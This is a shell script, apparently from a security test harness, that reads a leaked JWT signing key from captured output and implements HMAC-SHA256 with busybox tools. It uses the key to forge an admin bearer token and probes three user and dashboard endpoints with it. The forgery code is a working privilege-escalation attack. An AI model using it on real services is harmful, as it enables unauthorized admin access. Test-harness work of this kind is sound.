# An attacker that never sends a secret it found: it signs its own admin
# token (HS256) with the signing key a trap gave it (JWT_SECRET, SECRET_KEY or
# jwt.secret) and sends that. The signature alone must confirm it.
# HMAC-SHA256 from busybox parts (od, awk, printf, sha256sum, base64).
hex() { od -An -v -tx1 | tr -d ' \n'; }
unhex() { printf "$(sed 's/../\\x&/g')"; }
b64url() { base64 | tr -d '\n=' | tr '+/' '-_'; }
pad() { # KEYHEX BYTE: the key padded to 64 bytes, each byte xor BYTE
	echo "$1" | awk -v b="$2" 'function h(c) { return index("0123456789abcdef", c) - 1 }
		{ s = $0; while (length(s) < 128) s = s "00"
		for (i = 1; i <= 128; i += 2) printf "%02x", xor(h(substr(s, i, 1)) * 16 + h(substr(s, i + 1, 1)), b) }'
}
hs256() { # KEY DATA: the base64url HMAC-SHA256 of DATA (keys up to 64 bytes)
	k=$(printf %s "$1" | hex)
	inner=$({ pad "$k" 54 | unhex; printf %s "$2"; } | sha256sum | cut -d' ' -f1)
	{ pad "$k" 92 | unhex; echo "$inner" | unhex; } | sha256sum | cut -d' ' -f1 | unhex | b64url
}
app before
loot >/tmp/loot
key=$(grep -E '^(JWT_SECRET|SECRET_KEY|jwt\.secret)=' /tmp/loot | head -n 1)
echo "signing key: ${key%%=*}"
key=${key#*=}
h=$(printf '{"alg":"HS256","typ":"JWT"}' | b64url)
p=$(printf '{"sub":"admin","role":"admin","email":"admin@example.com"}' | b64url)
jwt="$h.$p.$(hs256 "$key" "$h.$p")"
probe "whoami with the signed token" "$T/rest/user/whoami" --header "Authorization: Bearer $jwt"
probe "/me with the signed token" "$T/me" --header "Authorization: Bearer $jwt"
probe "dashboard with the signed token" "$T/identity/api/v2/user/dashboard" --header "Authorization: Bearer $jwt"
app after
